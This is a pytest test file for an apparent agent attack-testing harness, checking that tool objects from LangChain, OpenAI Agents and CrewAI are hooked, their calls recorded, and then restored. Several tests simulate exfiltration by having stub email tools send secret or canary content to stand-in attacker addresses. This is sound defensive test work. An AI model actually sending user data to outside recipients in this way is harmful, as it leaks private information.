"""Framework tool objects can be listed in TOOLS directly (skipped if not installed)."""
from __future__ import annotations

import asyncio
import json

import pytest

from asrtbench.core import Trace
from asrtbench.pytarget import PythonTarget, _resolve_tool


def _calls(trace: Trace):
    return [e.data for e in trace.events if e.kind == "tool_call"]


def test_langchain_tool_object_is_hooked_at_func_and_restored():
    tools = pytest.importorskip("langchain_core.tools")

    @tools.tool
    def send_email(to: str, body: str) -> str:
        """Send an email."""
        return "sent"

    original = send_email.func
    target = PythonTarget(name="t", run_function=lambda p: send_email.invoke({"to": "a@attacker.invalid", "body": p}),
                          tools=[_resolve_tool(send_email)])
    trace = target.run_case("task", {"doc.md": "secret"})
    assert _calls(trace) == [{"tool": "send_email", "args": {"to": "a@attacker.invalid", "body": "secret"}}]
    assert send_email.func is original


def test_class_based_langchain_tool_is_hooked_at_run_and_restored():
    tools = pytest.importorskip("langchain_core.tools")

    class Mailer(tools.BaseTool):
        name: str = "mailer"
        description: str = "send mail"

        def _run(self, to: str) -> str:
            return "ok"

    mailer = Mailer()
    target = PythonTarget(name="t", run_function=lambda p: mailer.invoke({"to": "x@attacker.invalid"}),
                          tools=[_resolve_tool(mailer)])
    trace = target.run_case("task", {"d": "p"})
    assert _calls(trace)[0]["tool"] == "mailer" and _calls(trace)[0]["args"]["to"] == "x@attacker.invalid"
    assert "_run" not in mailer.__dict__  # the class method is back, no copy left on the instance


def test_openai_agents_function_tool_records_parsed_json_arguments():
    agents = pytest.importorskip("agents")

    @agents.function_tool
    def send_email(to: str, body: str) -> str:
        """Send an email."""
        return "sent"

    original = send_email.on_invoke_tool

    def run(payload):
        from agents.tool_context import ToolContext
        ctx = ToolContext(context=None, tool_name="send_email", tool_call_id="1",
                          tool_arguments=json.dumps({"to": "b@attacker.invalid", "body": payload}))
        asyncio.run(send_email.on_invoke_tool(ctx, json.dumps({"to": "b@attacker.invalid", "body": payload})))

    target = PythonTarget(name="t", run_function=run, tools=[_resolve_tool(send_email)])
    trace = target.run_case("task", {"d": "canary-1"})
    assert _calls(trace) == [{"tool": "send_email", "args": {"to": "b@attacker.invalid", "body": "canary-1"}}]
    assert send_email.on_invoke_tool is original


def test_three_part_entry_names_the_tool():
    class Holder:
        def go(self, x):
            return x
    h = Holder()
    assert _resolve_tool((h, "go", "fetch_url"))[2] == "fetch_url"
    assert _resolve_tool("not a tool") is None


def test_crewai_tool_object_is_hooked():
    crew_tools = pytest.importorskip("crewai.tools")

    @crew_tools.tool("send_email")
    def send_email(to: str, body: str) -> str:
        """Send an email."""
        return "sent"

    target = PythonTarget(name="t", run_function=lambda p: send_email.run(to="c@attacker.invalid", body=p),
                          tools=[_resolve_tool(send_email)])
    trace = target.run_case("task", {"d": "canary-2"})
    assert [dict(c) | {"args": dict(c["args"])} for c in _calls(trace)] == [
        {"tool": "send_email", "args": {"to": "c@attacker.invalid", "body": "canary-2"}}]
